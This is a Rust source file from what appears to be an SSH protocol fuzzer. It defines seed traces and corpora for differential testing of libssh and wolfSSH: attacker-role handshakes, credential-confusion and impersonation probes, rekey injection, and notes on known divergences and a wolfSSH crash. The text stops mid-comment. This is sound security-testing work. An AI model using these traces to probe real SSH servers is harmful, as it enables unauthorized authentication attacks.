use puffin::agent::{AgentDescriptor, AgentName};
use puffin::algebra::signature::Signature;
use puffin::algebra::{DYTerm, Term};
use puffin::term;
use puffin::trace::{Action, InputAction, OutputAction, Precomputation, Source, Step, Trace};

use crate::protocol::{
    AgentType, RawSshMessageFlight, SshDescriptorConfig, SshProtocolBehavior, SshProtocolTypes,
};
use crate::query::SshQueryMatcher;
use crate::ssh::fn_impl::*;
use crate::ssh::message::{
    CompressionAlgorithms, EncryptionAlgorithms, ExchangeHash, KexAlgorithms, MacAlgorithms,
    RawSshMessage, SessionId, SharedSecret, SignatureSchemes, SshBytes, SshMessage,
};

// ── Corpus ─────────────────────────────────────────────────────────────────

/// The `default` corpus (`SshProtocolBehavior::corpus_registry`): the differential corpus.
pub fn create_corpus(
    _put: &dyn puffin::put_registry::Factory<SshProtocolBehavior>,
) -> Vec<(Trace<SshProtocolTypes>, &'static str)> {
    // The corpus does not depend on the PUT; delegate to a factory-free builder so
    // the corpus-composition invariant (which seeds are in the 0-diff differential
    // corpus vs. which divergent probes must stay OUT) is unit-testable without a
    // built harness — see `mod tests::differential_corpus_composition_invariant`.
    build_corpus()
}

/// The `with-divergent` corpus: the differential corpus plus `divergent_seeds`, for
/// single-PUT parser/crash campaigns (`-T <put> experiment -c with-divergent`).
pub fn create_with_divergent_corpus(
    _put: &dyn puffin::put_registry::Factory<SshProtocolBehavior>,
) -> Vec<(Trace<SshProtocolTypes>, &'static str)> {
    let mut corpus = build_corpus();
    corpus.extend(divergent_seeds());
    corpus
}

/// Factory-free builder of the DIFFERENTIAL (0-diff-required) corpus (see
/// [`create_corpus`]).
pub fn build_corpus() -> Vec<(Trace<SshProtocolTypes>, &'static str)> {
    let client = AgentName::first();
    let server = client.next();

    // Only seeds that complete a full handshake are kept (the legacy mutual /
    // pre-crypto stub seeds were pruned). The chacha20 *_full seeds complete on
    // libssh; the *_aesgcm seeds complete on BOTH libssh and wolfSSH.
    //
    // On this branch the cross-vendor differential corpus is restricted to the
    // seeds that complete IDENTICALLY on both libssh and wolfSSH (the AES-GCM
    // client seeds). The other seeds do not (chacha20/ctr are libssh-only;
    // server-attacker / channel / rekey / ext-info / two-party seeds diverge
    // cross-vendor), so they would become spurious objectives and starve the
    // differential corpus — they are commented out below but kept documented
    // (and their `seed_*` functions remain defined above) for single-PUT campaigns.
    //
    // The `with-divergent` corpus adds the divergent seeds for single-PUT
    // parser/crash campaigns; see [`divergent_seeds`].
    vec![
        // (
        //     seed_client_attacker_full(server),
        //     "seed_client_attacker_full",
        // ),
        // (
        //     seed_server_attacker_full(client),
        //     "seed_server_attacker_full",
        // ),
        // SERVER-attacker (the PUT is the CLIENT): the only seed that fuzzes the
        // libssh / wolfSSH CLIENT parsers differentially. Promoted once it became
        // genuinely 0-diff: the c2s decryption recipe compares each client's
        // encrypted stream (before, a client-PUT comparison was vacuous), and the
        // libssh client harness was aligned with wolfSSH_connect() (pinned
        // algorithms, fixed user, "none" probe, session channel + shell). Both
        // clients now emit the same 6-message c2s transcript; stable over repeated
        // runs. (The ChaCha20 `seed_server_attacker_full` above stays out: chacha
        // is not negotiated in the differential.)
        (
            seed_server_attacker_full_aesgcm(client),
            "seed_server_attacker_full_aesgcm",
        ),
        // The same, continued into the connection protocol: the attacker reads the
        // client's CHANNEL_OPEN from its decrypted c2s stream and answers on the
        // channel number each client chose (confirmation + shell reply). 0-diff;
        // both clients reach DONE.
        (
            seed_server_attacker_session_aesgcm(client),
            "seed_server_attacker_session_aesgcm",
        ),
        // The base session: password login, then a session channel and an exec
        // request. The request addresses the channel each server confirmed (libssh
        // 43, wolfSSH 0), read from its decrypted CHANNEL_OPEN_CONFIRMATION, so
        // both stacks process it (a hard-coded channel 0 is dropped by libssh; the
        // corpus used to cut these seeds before the channel for that reason).
        (
            seed_client_attacker_full_aesgcm(server),
            "seed_client_attacker_full_aesgcm",
        ),
        // (The password-CHANGE positive control, `seed_client_attacker_passwd_change`, moved to
        // `divergent_seeds`: libssh grants a change request, every
        // wolfSSH build refuses it.)
        // TCP/IP forwarding (RFC 4254 §7): an authorized tcpip-forward global
        // request + direct-tcpip channel open, both ACCEPTED by both stacks (shared
        // ssh_creds_forward_authorized boundary; wolfSSH FwdCb + libssh
        // global-request/message callbacks). It is post-filter 0-diff BECAUSE the
        // one genuine wolfSSH deviation it exercises — the REQUEST_SUCCESS port echo
        // for a non-zero requested port — is now permanently shadowed
        // (is_fwd_reqsuccess_port_echo_diff, gated behind SHADOW_KNOWN_BUGS; filed
        // as wolfSSL/wolfssh#1246). Registering it here
        // gives the forwarding accept path real differential-campaign coverage while
        // the known, documented port-echo stays quiet. Any OTHER forwarding
        // divergence (accept-vs-reject, a second changed message, a non-port-echo
        // response_data delta) is NOT shadowed and surfaces as an objective.
        (
            seed_client_attacker_forwarding(server),
            "seed_client_attacker_forwarding",
        ),
        // Non-AEAD suite (aes256-ctr + hmac-sha2-256): drives the separate
        // cipher + separate-MAC code path, distinct from the AEAD seeds.
        // (
        //     seed_client_attacker_full_ctr(server),
        //     "seed_client_attacker_full_ctr",
        // ),
        // Publickey login as userAttackerAuthorized — the baseline for comparing whom each server
        // authenticated: a mutation that makes one server authenticate a different
        // key is a difference in the claims. The chacha20 variant is libssh-only;
        // the aesgcm variant completes on both libssh and wolfSSH.
        // (
        //     seed_client_attacker_pubkey(server),
        //     "seed_client_attacker_pubkey",
        // ),
        (
            seed_client_attacker_pubkey_aesgcm(server),
            "seed_client_attacker_pubkey_aesgcm",
        ),
        // It is also the credential-confusion entry point.
        // From here the DY mutator explores the credential space under differential
        // comparison — swapping the username / pubkey blob / signature across the
        // identities — so a mutation that makes one stack AUTHENTICATE a pairing the other
        // rejects surfaces as a real accept/reject (UserAuthSuccess vs Failure)
        // divergence. The explicit *rejection* seeds (impersonate / unauthorized
        // key) stay single-PUT only: both stacks correctly reject, but they flush
        // USERAUTH_FAILURE at different s2c counter positions, so the decryption
        // recipe aligns on one side only — the same flush-timing wall documented
        // for the channel-number query. Not a bug; just not positionally clean.
        // Session layer: authenticated channel with full connection-protocol
        // traffic (window-adjust / data / extended-data / eof / close). PROMOTED:
        // 0-diff cross-vendor. Both stacks now decode the WHOLE channel flow
        // (setup CHANNEL_OPEN_CONFIRMATION through teardown WINDOW_ADJUST / EOF /
        // CLOSE). Two harness/comparison pieces made this possible: (1) the libssh
        // harness now drives channel data/eof/close callbacks symmetrically with
        // wolfSSH's worker (it consumes data -> WINDOW_ADJUST, answers EOF/CLOSE);
        // (2) the seed re-addresses channel traffic to each stack's actual channel
        // number, read from its decrypted CHANNEL_OPEN_CONFIRMATION (libssh 43 vs
        // wolfSSH 0), resolved per-PUT (fn_s2c_confirmation_sender_channel) — a
        // hard-coded recipient_channel=0 would be silently dropped by libssh. The
        // sole residual — WINDOW_ADJUST bytes_to_add (window-credit policy differs
        // per stack) — is #[comparable_ignore]'d as benign flow-control.
        (
            seed_client_attacker_channel_data(server),
            "seed_client_attacker_channel_data",
        ),
        // Client-initiated rekey (RFC 4253 §9), mutable rekey KEXINIT. PROMOTED:
        // 0-diff cross-vendor now that uniformise + semantic alignment + flight
        // decryption are in place (the earlier "diverges" note was stale).
        (
            seed_client_attacker_rekey(server),
            "seed_client_attacker_rekey",
        ),
        // RFC 8308 ext-info parser. PROMOTED: 0-diff cross-vendor.
        (
            seed_client_attacker_ext_info(server),
            "seed_client_attacker_ext_info",
        ),
        // Session requests: channel open / exec / unknown global
        // request / EOF / CLOSE, each answered by its own s2c flight, the later
        // ones addressed to the channel read back from the first reply. 0-diff
        // cross-vendor (stable over repeated runs) once the libssh harness's
        // global-request callback replied like libssh's own default. Its
        // `fn_u32_auto` counters let mutations drop / reorder whole round-trips.
        (
            seed_client_attacker_session_requests(server),
            "seed_client_attacker_session_requests",
        ),
        // COMPLETED rekey: the new keys are derived from the server's own rekey
        // KEXINIT / KEX_ECDH_REPLY (decrypted from its s2c stream), then traffic is
        // sent under them. 0-diff cross-vendor; both stacks answer in the new epoch.
        (
            seed_client_attacker_rekey_complete(server),
            "seed_client_attacker_rekey_complete",
        ),
        // Publickey query-then-sign: signs for the key blob the server echoed in its
        // USERAUTH_PK_OK (decrypted from its s2c stream). 0-diff cross-vendor.
        (
            seed_client_attacker_pubkey_query(server),
            "seed_client_attacker_pubkey_query",
        ),
        // Flow control from the server's own limits: one CHANNEL_DATA of exactly
        // min(window, max packet) from its decrypted confirmation. 0-diff.
        (
            seed_client_attacker_flow_control(server),
            "seed_client_attacker_flow_control",
        ),
        // Credential-confusion REJECTION seeds (impersonation: userHonest's name with the
        // attacker's authorized key; and userAttackerUnauthorized's key). PROMOTED: 0-diff
        // cross-vendor. Both stacks correctly reject the same (user, key) pairing, and —
        // now that the post-KEX claim exposes the session id (H) even when auth is
        // rejected — both decode the encrypted SERVICE_ACCEPT + USERAUTH_FAILURE, which
        // the key-aligned transcript compares position-independently. (The earlier
        // "flush-timing wall, single-PUT only" note is stale: the wall was a
        // positional-alignment artifact the AlignedTranscript removes, and the
        // no-decryption-on-failed-auth gap is closed by the post-KEX claim.)
        // The DY mutator explores the credential space from here: a mutation that
        // makes one stack ACCEPT a pairing the other rejects surfaces as an
        // accept/reject (UserAuthSuccess vs Failure) divergence.
        (
            seed_client_attacker_impersonate_honest(server),
            "seed_client_attacker_impersonate_honest",
        ),
        (
            seed_client_attacker_unauthorized_key(server),
            "seed_client_attacker_unauthorized_key",
        ),
        // Two real PUTs relayed by the attacker — the substrate a matching-conversation
        // oracle would need, to flag mutations that desync the relayed transcript
        // (Terrapin-style). SSH has no such oracle yet (`violation.rs`).
        // (
        //     seed_handshake_two_party(client, server),
        //     "seed_handshake_two_party",
        // ),
        // (The packet-granular honest relay `seed_handshake_two_party_packet_complete`
        // — the Terrapin substrate — is in the `with-divergent` corpus, see [`divergent_seeds`].)
    ]
}

/// Richer, cross-vendor-DIVERGING seeds for single-PUT parser/crash campaigns: the
/// `with-divergent` corpus adds them to the differential one. Kept out of the
/// differential corpus (they don't complete identically on both stacks, so they would
/// flood a differential campaign with benign objectives) but useful to exercise, one
/// stack at a time, an injected rekey, the incomplete-rekey window (RFC 4253 §7.1) and
/// an honest relay between two real stacks. Promote a seed to the differential corpus
/// once its divergence class is bucketed.
/// The (seed, PUT) pairs whose execution aborts the process: a crash of the PUT under ASan
/// (`abort_on_error`), found by running the seeds, not judged here.
/// The tests that run every seed on every PUT skip them ([`aborts`]): an abort ends the whole test
/// binary. A campaign on such a PUT sees the crash at once, as an objective.
/// - `seed_client_attacker_kbdint` on wolfSSH 1.4.20: an ASan SEGV, a call through a null pointer,
///   during the keyboard-interactive login (seen on `wolfssh1420-asan-fix-all`, the other 1.4.20
///   build is skipped with it). That build has no keyboard-interactive, and the harness sets no
///   callback for it; 1.4.21 and 1.5.0, built the same way, refuse the request. (wolfSSH 1.6.0 is
///   built with keyboard-interactive.)
pub const ABORTS: &[(&str, &str)] = &[("seed_client_attacker_kbdint", "wolfssh1420")];

/// Whether running the seed `seed` on a build of the PUT `put` (`<put>` or `<put>-<variant>`)
/// aborts the process ([`ABORTS`]). Whole names only: a longer seed name sharing the prefix is
/// another seed.
pub fn aborts(seed: &str, put: &str) -> bool {
    ABORTS.iter().any(|(s, p)| {
        let build = put
            .strip_prefix(p)
            .is_some_and(|rest| rest.is_empty() || rest.starts_with('-'));
        seed == *s && build
    })
}

/// The template seeds of each oracle rule (`crate::wire_oracle::RULES`): honest
/// traces, in the corpora, that place the agents, messages and modes so that a mutation can reach a
/// defect the rule detects. The wiretap test runs them clean on every PUT; a lib test checks that
/// every rule has one.
pub const TEMPLATES: &[(&str, &[&str])] = &[
    (
        "SM1",
        &[
            "seed_client_attacker_rekey_complete",
            "seed_server_attacker_full_aesgcm",
        ],
    ),
    ("UA0", &["seed_client_attacker_full_aesgcm"]),
    (
        "SM2",
        &[
            "seed_client_attacker_kexinit_injection",
            "seed_client_attacker_rekey_complete",
        ],
    ),
    ("SM3", &["seed_client_attacker_flow_control"]),
    (
        "SM4",
        &[
            "seed_client_attacker_full_aesgcm",
            "seed_server_attacker_session_aesgcm",
        ],
    ),
    (
        "UA1",
        &[
            "seed_client_attacker_full_aesgcm",
            "seed_client_attacker_pubkey_aesgcm",
            "seed_client_attacker_kbdint",
        ],
    ),
    (
        "UA2",
        &[
            "seed_client_attacker_impersonate_honest",
            "seed_client_attacker_unauthorized_key",
        ],
    ),
    ("UA4", &["seed_client_attacker_pubkey_aesgcm"]),
    ("UA7", &["seed_client_attacker_pubkey_hostbound"]),
    ("SM5", &["seed_server_attacker_session_aesgcm"]),
    (
        "SM8",
        &["seed_client_attacker_kbdint", "seed_server_attacker_kbdint"],
    ),
    ("UA6", &["seed_client_attacker_passwd_change"]),
    ("UA5", &["seed_client_attacker_kbdint"]),
    (
        "HA1",
        &[
            "seed_server_attacker_full_aesgcm",
            "seed_server_attacker_session_aesgcm",
        ],
    ),
    ("HA2", &["seed_server_attacker_session_aesgcm_untrusted"]),
    (
        "FR1",
        &[
            "seed_client_attacker_full_aesgcm",
            "seed_server_attacker_session_aesgcm",
        ],
    ),
    (
        "FR2",
        &[
            "seed_client_attacker_full_aesgcm",
            "seed_server_attacker_session_aesgcm",
        ],
    ),
    (
        "SEC1",
        &[
            "seed_server_attacker_session_aesgcm",
            "seed_server_attacker_kbdint",
        ],
    ),
    (
        "SM6",
        &[
            "seed_client_attacker_strict_kex",
            "seed_server_attacker_strict_kex",
        ],
    ),
    (
        "SM7",
        &[
            "seed_handshake_two_party_packet_complete",
            "seed_handshake_two_party_kbdint",
            "seed_handshake_two_party_publickey",
        ],
    ),
    (
        "HA3",
        &[
            "seed_handshake_two_party_packet_complete",
            "seed_handshake_two_party_kbdint",
            "seed_handshake_two_party_publickey",
        ],
    ),
    (
        "UA3",
        &[
            "seed_handshake_two_party_packet_complete",
            "seed_handshake_two_party_kbdint",
            "seed_handshake_two_party_publickey",
        ],
    ),
    ("ORD", &["seed_client_attacker_flow_control"]),
];

/// The same login with strict KEX announced (`kex-strict-c/-s-v00@openssh.com`, OpenSSH
/// `PROTOCOL`): the attacker's KEXINIT appends the marker to its KEX list, and the PUTs offer it,
/// so the initial key exchange is strict (SM6's template).
pub fn seed_client_attacker_strict_kex(server: AgentName) -> Trace<SshProtocolTypes> {
    with_strict_kex(
        seed_client_attacker_full_aesgcm(server),
        term! { fn_algo_kex_strict_c },
    )
}

/// The server-attacker session with strict KEX announced (see [`seed_client_attacker_strict_kex`]).
pub fn seed_server_attacker_strict_kex(client: AgentName) -> Trace<SshProtocolTypes> {
    with_strict_kex(
        seed_server_attacker_session_aesgcm(client),
        term! { fn_algo_kex_strict_s },
    )
}

/// `trace` with `marker` appended to the attacker's KEX list (curve25519-sha256 alone in the
/// AES-GCM seeds), everywhere the KEXINIT term occurs (the message and the exchange hash).
fn with_strict_kex(
    trace: Trace<SshProtocolTypes>,
    marker: Term<SshProtocolTypes>,
) -> Trace<SshProtocolTypes> {
    let from = term! { fn_kex_algos((fn_namelist_1((fn_algo_curve25519_sha256)))) };
    let to = term! { fn_kex_algos((fn_namelist_append((fn_namelist_1((fn_algo_curve25519_sha256))), (@marker)))) };
    fn walk(
        t: &mut Term<SshProtocolTypes>,
        from: &Term<SshProtocolTypes>,
        to: &Term<SshProtocolTypes>,
        n: &mut usize,
    ) {
        if t == from {
            *t = to.clone();
            *n += 1;
        } else if let DYTerm::Application(_, args) = &mut t.term {
            for a in args {
                walk(a, from, to, n);
            }
        }
    }
    let mut out = trace;
    let mut n = 0;
    for step in &mut out.steps {
        if let Action::Input(input) = &mut step.action {
            walk(&mut input.recipe, &from, &to, &mut n);
            for p in &mut input.precomputations {
                walk(&mut p.recipe, &from, &to, &mut n);
            }
        }
    }
    assert!(n > 0, "the seed has no AES-GCM KEX list to mark");
    out
}

pub fn divergent_seeds() -> Vec<(Trace<SshProtocolTypes>, &'static str)> {
    let client = AgentName::first();
    let server = client.next();
    vec![
        // (channel_data was PROMOTED to the differential corpus above, now that
        // the libssh harness drives channel data/eof/close symmetrically and
        // the seed re-addresses channel traffic per-PUT. The credential-
        // confusion REJECTION seeds impersonate_honest / unauthorized_key
        // were likewise promoted, once the post-KEX claim let their encrypted
        // USERAUTH_FAILURE decode on both stacks. None are registered here now.)
        // Peer-initiated-rekey conformance probe: inject a valid KEXINIT after
        // NewKeys, then non-KEX traffic. Single-PUT (drives each stack's rekey
        // state machine); the confirmed-correct behaviour was validated with a
        // fresh-build TCP reproducer outside the fuzzer.
        // DELIBERATELY kept out of the differential corpus: it diverges BY
        // DESIGN on the strict-kex / rekey-discipline difference (libssh
        // withholds userauth while the injected rekey is pending; wolfSSH 1.5.0
        // proceeds) — a NIL-impact conformance difference, fixed upstream in
        // wolfSSL/wolfssh#1200 (wolfSSH's lack of the Terrapin-affected
        // ciphers neutralises any exploitability). wolfSSH 1.6.0 ends the
        // connection at the SERVICE_REQUEST sent during the pending rekey
        // (message ID not allowed, -1094). Including it differentially
        // would just re-report this closed finding on every run; legitimate
        // (0-diff) rekey coverage is already provided by the `rekey` seed.
        (
            seed_client_attacker_kexinit_injection(server),
            "seed_client_attacker_kexinit_injection",
        ),
        // Auto-counter §7.1 discovery seed: honest 0-diff channel session with
        // `fn_u32_auto` c2s counters + a trailing rekey KEXINIT. A single
        // adjacent SwapMutator move strands app traffic after the incomplete
        // rekey (§7.1), and `preprocess_trace` renumbers the shifted packets so
        // their GCM nonces stay valid — the mechanism that makes §7.1
        // fuzz-discoverable rather than only hand-reproducible. See the seed
        // docstring.
        (
            seed_client_attacker_rekey_channel_auto(server),
            "seed_client_attacker_rekey_channel_auto",
        ),
        // LEGIT (Tier-1) §7.1 auto-discovery seed: honest 0-diff rekey with NO
        // app traffic near the window — the mutator must introduce non-KEX
        // traffic into the incomplete-rekey window on its own (harder, more
        // autonomous). See the seed docstring.
        (
            seed_client_attacker_rekey_auto(server),
            "seed_client_attacker_rekey_auto",
        ),
        // Honest two-party relay (a real client PUT against a real server PUT,
        // packet-granular): both peers complete on libssh and wolfSSH, and it
        // is even 0-diff cross-vendor. The relaying attacker cannot decrypt, but
        // the differential decrypts each peer's output from the key-exchange
        // secrets of the peer's own claims; still, a divergence would mix client-
        // and server-side behaviour of four implementations. So single-PUT: it
        // lets the mutator corrupt / drop / reorder messages BETWEEN two real
        // stacks (the Terrapin neighbourhood is two mutations away; see the seed
        // docstring).
        (
            seed_handshake_two_party_packet_complete(client, server),
            "seed_handshake_two_party_packet_complete",
        ),
        // The same relay with the two other login methods (the two-party rules SM7, HA3 and UA3
        // on each method), the server listing only that
        // one.
        (
            seed_handshake_two_party_kbdint(client, server),
            "seed_handshake_two_party_kbdint",
        ),
        // The host-bound publickey method, the template of UA7.
        (
            seed_client_attacker_pubkey_hostbound(server),
            "seed_client_attacker_pubkey_hostbound",
        ),
        (
            seed_handshake_two_party_publickey(client, server),
            "seed_handshake_two_party_publickey",
        ),
        // A client that offers its key first: wolfSSH up to 1.6.0 logs in by password, libssh and
        // wolfSSH's development branch by publickey (a divergence by design).
        (
            seed_handshake_two_party_key_first(client, server),
            "seed_handshake_two_party_key_first",
        ),
        // The password-CHANGE request (RFC 4252 §8; issue #1047 item 6), the positive control of
        // its message format: libssh grants it (UA6, acknowledged for libssh), every
        // wolfSSH build refuses it.
        (
            seed_client_attacker_passwd_change(server),
            "seed_client_attacker_passwd_change",
        ),
        // Honest keyboard-interactive logins, one per attacker role. Divergent: a wolfSSH build
        // without keyboard-interactive refuses them.
        (
            seed_client_attacker_kbdint(server),
            "seed_client_attacker_kbdint",
        ),
        (
            seed_server_attacker_kbdint(client),
            "seed_server_attacker_kbdint",
        ),
        // Rule coverage (`TEMPLATES`): a client refusing an untrusted host key
        // (HA2), and strict KEX announced by the attacker (SM6, which applies only then).
        (
            seed_server_attacker_session_aesgcm_untrusted(client),
            "seed_server_attacker_session_aesgcm_untrusted",
        ),
        (
            seed_client_attacker_strict_kex(server),
            "seed_client_attacker_strict_kex",
        ),
        (
            seed_server_attacker_strict_kex(client),
            "seed_server_attacker_strict_kex",
        ),
        // NOTE: the DIVERGING RFC-conformance PROBE seeds are DELIBERATELY NOT
        // registered here — they diverge BY DESIGN and are kept only as
        // callable, documented reproducers / regression fixtures (see
        // wolfSSL/wolfssh#1047):
        //   * bad_service     — USERAUTH_REQUEST service != "ssh-connection" (wolfSSH accepts,
        //     libssh rejects; fixed upstream in wolfSSH 0068d52e).
        //   * unknown_msg      — pre-auth unknown/high-numbered message (item 7: libssh
        //     tolerates→Success, wolfSSH "message not allowed before user authentication").
        //   * dh_bad_exponent  — modular-DH KEXDH_INIT with e=0 (item 1: 0-diff, BOTH reject the
        //     out-of-range exponent). It is 0-diff but kept OUT of the differential corpus because
        //     it is a REJECT-path edge case, not a legit handshake; a legit group14 positive
        //     control needs modular-DH math in the mapper (deferred).
        // (The item-6 password-change probe was PROMOTED to the differential corpus above as a
        // legit 0-diff positive control — it is the one new surface with honest legit
        // coverage.) Honest 0-diff corpus coverage of the auth/handshake paths is
        // already provided by `seed_client_attacker_pubkey_aesgcm` /
        // `_full_aesgcm`, from which each is a single-message mutation.
        // Registering a divergent reproducer as a seed would only re-surface a
        // closed, documented finding on every run. (The SERVER-attacker seed
        // `seed_server_attacker_full_aesgcm`, which fuzzes the CLIENT-side
        // parsers, used to be registered here as single-PUT only; it is now in
        // the DEFAULT differential corpus above — so it is NOT repeated here,
        // which would double-register it under `with-divergent`.)
    ]
}

// ── Seed: client attacker with full handshake and encrypted post-NewKeys ──────
//
// The fuzzer acts as the SSH client; the server is a real libssh instance.
// We compute the exchange hash using the actual server ephemeral ECDH key and
// derive the encryption key so we can send properly encrypted post-NewKeys
// messages (ServiceRequest, UserAuthRequest, ChannelOpen, ChannelRequest).

pub fn seed_client_attacker_full(server: AgentName) -> Trace<SshProtocolTypes> {
    // Knowledge available after OutputAction + sending banner/kexinit/EcdhInit:
    //   (server, 0)[None]/RawSshMessage → server banner
    //   (server, 0)[None]/SshMessage    → server KexInit
    //   (server, 1)[None]/SshMessage    → server KexEcdhReply

    let server_banner_raw = term! { (server, 0)[None]/RawSshMessage };
    let server_banner_id = term! { fn_banner_id((@server_banner_raw)) };

    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    // Use RawSshMessage for K_S extraction (SshMessage lossy-parses RSA keys).
    // RawSshMessage indices: 0=Banner, 1=KexInit, 2=KexEcdhReply, 3=NewKeys
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };

    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };

    let shared = term! {
        fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub))
    };

    // Our kexinit mirrors server's algorithms.
    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            ((server, 0)[None]/KexAlgorithms),
            ((server, 0)[None]/SignatureSchemes),
            ((server, 0)[None]/EncryptionAlgorithms),
            ((server, 1)[None]/EncryptionAlgorithms),
            ((server, 0)[None]/MacAlgorithms),
            ((server, 1)[None]/MacAlgorithms),
            ((server, 0)[None]/CompressionAlgorithms),
            ((server, 1)[None]/CompressionAlgorithms),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };

    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };

    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id),
            (@server_banner_id),
            (@i_c),
            (@i_s),
            (@server_hostkey),
            (fn_client_ecdh_pubkey),
            (@server_ecdh_pub),
            (@shared)
        )
    };

    let enc_key = term! {
        fn_derive_enc_key_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash))))
    };

    // Sequence numbers: banner is NOT a binary packet.
    // Binary packets we send: KexInit(0), KexEcdhInit(1), NewKeys(2)
    // First encrypted packets: ServiceRequest(3), AuthRequest(4),
    //   ChannelOpen(5), ChannelRequest(6)
    let svc_req = term! {
        fn_encrypt_packet(
            (fn_service_request((fn_ssh_userauth))),
            (@enc_key),
            (fn_u32_3)
        )
    };
    let auth_req = term! {
        fn_encrypt_packet(
            (fn_user_auth_request(
                (fn_username_attacker_authorized),
                (fn_ssh_connection),
                (fn_method_password),
                (fn_password_auth_data((fn_password_attacker_authorized)))
            )),
            (@enc_key),
            (fn_u32_4)
        )
    };
    let chan_open = term! {
        fn_encrypt_packet(
            (fn_channel_open(
                (fn_channel_session),
                (fn_channel_id_0),
                (fn_u32_1),
                (fn_u32_2),
                (fn_empty_bytes_vec)
            )),
            (@enc_key),
            (fn_u32_5)
        )
    };
    let chan_req = term! {
        fn_encrypt_packet(
            (fn_channel_request(
                (fn_u32_0),
                (fn_channel_exec),
                (fn_true),
                (fn_exec_payload((fn_exec_command_userauth)))
            )),
            (@enc_key),
            (fn_u32_6)
        )
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            InputAction::new_step(server, term! { @svc_req }),
            InputAction::new_step(server, term! { @auth_req }),
            InputAction::new_step(server, term! { @chan_open }),
            InputAction::new_step(server, term! { @chan_req }),
        ],
        ..Default::default()
    }
}

// ── Seed: client attacker authenticating with PUBLIC KEY (userAttackerAuthorized) ─
//
// Same handshake as seed_client_attacker_full, but instead of password auth the
// fuzzer logs in with publickey method, signing the RFC 4252 §7 blob with client
// the key of userAttackerAuthorized, the attacker's own authorized account.
// This is the honest baseline for comparing whom each server authenticated: it
// completes as A, and a mutation that makes one server authenticate a *different*
// key is a difference in the claims.
pub fn seed_client_attacker_pubkey(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_raw = term! { (server, 0)[None]/RawSshMessage };
    let server_banner_id = term! { fn_banner_id((@server_banner_raw)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            ((server, 0)[None]/KexAlgorithms),
            ((server, 0)[None]/SignatureSchemes),
            ((server, 0)[None]/EncryptionAlgorithms),
            ((server, 1)[None]/EncryptionAlgorithms),
            ((server, 0)[None]/MacAlgorithms),
            ((server, 1)[None]/MacAlgorithms),
            ((server, 0)[None]/CompressionAlgorithms),
            ((server, 1)[None]/CompressionAlgorithms),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let enc_key = term! { fn_derive_enc_key_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };

    let svc_req = term! {
        fn_encrypt_packet((fn_service_request((fn_ssh_userauth))), (@enc_key), (fn_u32_3))
    };

    // Publickey auth: sign the §7 blob (over the session id = exchange hash) with
    // the attacker's authorized key, then carry its blob + the signature in the request.
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (fn_session_id_from_hash((@exch_hash))), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_encrypt_packet(
            (fn_user_auth_request(
                (fn_username_attacker_authorized),
                (fn_ssh_connection),
                (fn_method_publickey),
                (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
            )),
            (@enc_key),
            (fn_u32_4)
        )
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            InputAction::new_step(server, term! { @svc_req }),
            InputAction::new_step(server, term! { @auth_req }),
        ],
        ..Default::default()
    }
}

// ── Sealed steps: AES-GCM key material as precomputations (F-41) ──────────────
//
// puffin's mutators and its term-size caps (`max_term_size`, `max_result_term_size`)
// only see an input step's `recipe`, never its precomputations. A sealed step
// precomputes the key material of its key epoch, and its recipe reads it by label:
